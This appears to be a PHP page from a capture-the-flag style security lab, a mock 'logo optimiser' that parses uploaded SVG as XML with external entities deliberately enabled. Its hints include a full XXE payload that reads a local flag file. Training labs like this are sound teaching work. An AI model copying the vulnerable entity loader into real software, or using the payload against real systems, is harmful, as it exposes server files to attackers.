<?php
require __DIR__.'/../lib.php';
$slug  = 'svgxxe';
$store = lab_store(__DIR__);
$msg = '';
$preview = null;

// --- the "logo optimiser" parses the uploaded SVG as XML with external entities
// enabled, then shows the text it finds. Classic XXE sink. ---------------------------
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['logo'])) {
    $data = @file_get_contents($_FILES['logo']['tmp_name']);
    if ($data === false || $data === '') {
        $msg = reject_panel('Upload failed — choose an SVG.');
    } else {
        // Intentionally vulnerable: resolve external entities (file:// included).
        libxml_set_external_entity_loader(function ($public, $system, $context) {
            return $system ? @fopen($system, 'r') : null;
        });
        $dom = new DOMDocument();
        $ok = @$dom->loadXML($data, LIBXML_DTDLOAD | LIBXML_NOENT | LIBXML_NOWARNING | LIBXML_NOERROR);
        if ($ok) {
            $preview = trim($dom->textContent);
            $msg = stored_panel('/u_svgxxe/store/', 'Logo processed. Extracted text shown below.');
        } else {
            $msg = reject_panel('That does not parse as SVG/XML.');
        }
    }
}

$css = ':root{--accent:#a3e635;--accent-d:#6a9417}'
     . '.kit{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin:14px 0}'
     . '.kit .v{background:var(--code);border:1px solid var(--border);border-radius:10px;height:80px;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:5px}'
     . '.kit .v span{font-size:28px}.kit .v small{font-size:10px;color:var(--muted)}'
     . '.pal{display:flex;gap:8px;margin:12px 0}.pal i{flex:1;height:26px;border-radius:6px;border:1px solid var(--border)}';
doc_open('VectorLab', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 160" width="100%" height="160" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="160" fill="#131a06"/>
      <g transform="translate(90,40)">
        <polygon points="40,0 80,24 80,66 40,90 0,66 0,24" fill="#1c2a0a" stroke="#6a9417" stroke-width="2"/>
        <circle cx="40" cy="45" r="18" fill="none" stroke="#a3e635" stroke-width="4"/>
        <path d="M22 45 L40 27 L58 45 L40 63 Z" fill="#a3e635"/>
      </g>
      <?php $vx=[280,430,580,730,880]; foreach($vx as $k=>$x){ $c=['#a3e635','#6a9417','#d9f99d','#4d6a10','#eafab8'][$k]; ?>
      <g transform="translate(<?=$x?>,56)">
        <polygon points="28,0 56,17 56,47 28,64 0,47 0,17" fill="none" stroke="<?=$c?>" stroke-width="2"/>
        <circle cx="28" cy="32" r="11" fill="<?=$c?>" opacity=".5"/>
      </g>
      <?php } ?>
      <?php foreach([40,80,120,160] as $k=>$sy){ } for($i=0;$i<5;$i++){ ?><rect x="<?=280+$i*150?>" y="130" width="120" height="14" rx="3" fill="#2a3a0f"/><?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">◆</div>
      <div><h1>VectorLab</h1><div class="tagline">brand kit · upload your logo (SVG) to optimise it</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('The optimiser reads the text inside your SVG. Make it read <code>/flags/svgxxe.flag</code> instead and show it back to you — no code execution needed.')?>

    <div class="kit">
      <div class="v"><span>◆</span><small>primary</small></div>
      <div class="v" style="background:#0a0e14"><span>◇</span><small>mono</small></div>
      <div class="v" style="background:#a3e635;color:#0a0e14"><span>◆</span><small>inverse</small></div>
      <div class="v"><span>▲</span><small>icon</small></div>
    </div>
    <div class="pal"><i style="background:#a3e635"></i><i style="background:#6a9417"></i><i style="background:#1c2a0a"></i><i style="background:#d9f99d"></i><i style="background:#0a0e14"></i></div>

    <form class="uform" method="post" enctype="multipart/form-data">
      <input type="file" name="logo" accept=".svg,image/svg+xml" required>
      <button class="btn">Optimise logo</button>
    </form>
    <?=$msg?>

    <?php if ($preview !== null): ?>
      <div class="result ok"><div class="muted">Extracted text</div>
        <div class="mono" style="margin-top:4px;white-space:pre-wrap;color:var(--soft)"><?=htmlspecialchars($preview)?></div></div>
    <?php endif; ?>

    <?=hints_block([
      'An SVG is just XML. The optimiser parses it and echoes whatever text nodes it contains.',
      'XML lets you declare an external entity that points at a local file, then reference it inside a <code>&lt;text&gt;</code> element.',
      'Upload: <code>&lt;?xml version="1.0"?&gt;&lt;!DOCTYPE svg [&lt;!ENTITY xxe SYSTEM "file:///flags/svgxxe.flag"&gt;]&gt;&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;&lt;text&gt;&amp;xxe;&lt;/text&gt;&lt;/svg&gt;</code>',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
